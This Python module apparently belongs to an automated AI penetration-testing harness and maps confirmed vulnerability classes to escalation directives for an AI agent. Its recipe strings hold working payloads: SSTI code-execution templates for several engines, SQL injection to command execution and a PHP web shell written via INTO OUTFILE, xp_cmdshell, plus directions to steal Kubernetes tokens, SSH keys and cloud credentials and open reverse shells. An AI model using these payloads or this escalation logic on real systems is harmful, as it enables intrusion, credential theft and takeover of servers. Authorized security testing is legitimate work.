"""Concrete weaponization recipes for confirmed-but-unescalated foothold primitives.

Depth-primacy helper (2026-12-21). The depth regression we measured is not that the
harness fails to *push* depth — it does — but that when a model stalls on the hard
weaponization step it is handed either an abstract "study the technique" nudge or a
redirect to breadth (close coverage cells). This module gives every "what next?"
surface (the stall steer, the recovery brief, the STUCK escalation, the skill-chain
nudge) a single source of truth: when a server-side foothold is CONFIRMED but NOT yet
weaponized to code execution, return the EXACT next action for that primitive.

It reuses ``core.session.phases.unweaponized_foothold_classes`` so the "is it
weaponized?" question stays single-sourced with the phase/depth logic — this module
adds no new gate, only better prose. Fail-soft everywhere: any error → None, so a
read/import problem never wedges a steer or a recovery brief.
"""
from __future__ import annotations

from core.finding_classifier import mentions_code_exec, foothold_class

# Foothold CLASS -> the concrete weaponization action a model should take next. Generic
# vuln-class tradecraft (not a per-target rule); the model adapts the payload to the
# live injection context. Every recipe ends by pointing at /post-exploit so the chain
# continues past the shell instead of stopping at the primitive.
_RECIPES: dict[str, str] = {
    "cmdi": (
        "CONFIRMED command injection is DIRECT code execution — do not stop at it. "
        "Weaponize NOW: run `id`/`whoami` to confirm, then establish a reverse shell "
        "(see /reverse-shell) or, in a container, read the K8s service-account token "
        "(/var/run/secrets/kubernetes.io/serviceaccount/token) and cloud metadata creds. "
        "Then chain into /post-exploit."
    ),
    "ssti": (
        "CONFIRMED SSTI → RCE. Execute per engine and confirm `id`: "
        "Jinja2 `{{ cycler.__init__.__globals__.os.popen('id').read() }}`, "
        "Twig `{{['id']|filter('system')}}`, "
        "Freemarker `<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}`, "
        "ERB `<%= `id` %>`. Then get a reverse shell and chain into /post-exploit."
    ),
    "deser": (
        "CONFIRMED insecure deserialization → RCE. Build the gadget chain for the stack "
        "(ysoserial for Java, phpggc for PHP, a pickle `__reduce__` payload for Python), "
        "deliver it, confirm code exec, then chain into /post-exploit."
    ),
    "upload": (
        "CONFIRMED unrestricted upload → RCE. Upload a web shell / polyglot that survives "
        "the filter (extension / content-type / magic-byte bypass), find its served path, "
        "execute `id`, then get a reverse shell and chain into /post-exploit."
    ),
    "sqli": (
        "CONFIRMED SQLi is a code-execution + file-read primitive, not just data access — "
        "escalate it NOW, don't file it as 'data exposure' and move on:\n"
        "  • PostgreSQL → RCE: `'; COPY (SELECT '') TO PROGRAM 'id'; --` (adapt quoting to "
        "the injection context; stack a 2nd statement, or use sqlmap --os-shell). File read: "
        "`UNION SELECT pg_read_file('/etc/passwd')` or pg_read_server_file().\n"
        "  • MySQL → `UNION SELECT '<?php system($_GET[0]);?>' INTO OUTFILE "
        "'/var/www/html/s.php'` (web-writable dir), or a UDF if secure_file_priv permits.\n"
        "  • MSSQL → `EXEC xp_cmdshell 'whoami'` (enable via sp_configure if disabled).\n"
        "Then read deployment secrets / the K8s SA token and chain into /post-exploit."
    ),
    "file_read": (
        "CONFIRMED arbitrary file read — turn it into access, don't stop at one file. "
        "Read deployment secrets and REUSE them: app config / .env / DB creds, SSH keys "
        "(~/.ssh/id_*), cloud creds (~/.aws/credentials), and in a pod the K8s "
        "service-account token (/var/run/secrets/kubernetes.io/serviceaccount/token) plus "
        "/etc/machine-id. Authenticate with what you recover, then chain into /post-exploit."
    ),
}

# Impact ordering — a direct code-exec class outranks a read/data class, so when several
# footholds are open the model is pointed at the highest-value one first.
_PRIORITY = ("cmdi", "ssti", "deser", "upload", "sqli", "file_read")

def unweaponized_classes(findings_data: dict | None, artifact_exists=None) -> set[str]:
    """The confirmed foothold classes that are NOT yet weaponized to code execution.

    Delegates to ``core.session.phases.unweaponized_foothold_classes`` (proven-chain /
    dismissed-lead aware) and additionally drops any class that already has a finding whose
    title/description reads as code-exec — so the hint fires on "never weaponized", not on
    "weaponized but the chain isn't filed yet". Fail-soft → empty set."""
    try:
        from core.session.phases import unweaponized_foothold_classes
    except Exception:
        return set()
    try:
        classes = set(unweaponized_foothold_classes(findings_data or {}, artifact_exists))
        if not classes:
            return set()
        exec_classes: set[str] = set()
        for f in (findings_data or {}).get("findings", []):
            if mentions_code_exec(str(f.get("title", "")), str(f.get("description", ""))):
                c = foothold_class(f)
                if c:
                    exec_classes.add(c)
        return classes - exec_classes
    except Exception:
        return set()


def next_recipe(findings_data: dict | None, artifact_exists=None) -> str | None:
    """Return the concrete weaponization directive for the highest-impact confirmed-but-
    unweaponized foothold, or None when there is none. ``findings_data`` should be the
    findings store dict (``{"findings": [...], "chains": [...]}``) so the proven-chain check
    is accurate; a dict without ``chains`` still works (the code-exec-finding guard in
    ``unweaponized_classes`` covers the already-weaponized case)."""
    classes = unweaponized_classes(findings_data, artifact_exists)
    if not classes:
        return None
    for cls in _PRIORITY:
        if cls in classes:
            return _RECIPES[cls]
    for cls in classes:  # future-proof: a class not in _PRIORITY
        if cls in _RECIPES:
            return _RECIPES[cls]
    return None


def next_recipe_from_workdir(workdir: str) -> str | None:
    """Convenience for the control plane / out-of-process callers: read ``findings.json``
    from a run workdir and return its weaponization recipe (or None), judged on the run's own
    artifacts. Fail-soft."""
    import json
    import os
    try:
        with open(os.path.join(workdir, "findings.json"), encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, list):
            data = {"findings": data}
        from core.coverage.evidence import file_in
        artifacts = os.path.join(workdir, "artifacts")

        def on_disk(artifact_id: str) -> bool:
            path = file_in(artifacts, artifact_id)
            return bool(path and path.exists())
        return next_recipe(data, on_disk)
    except Exception:
        return None
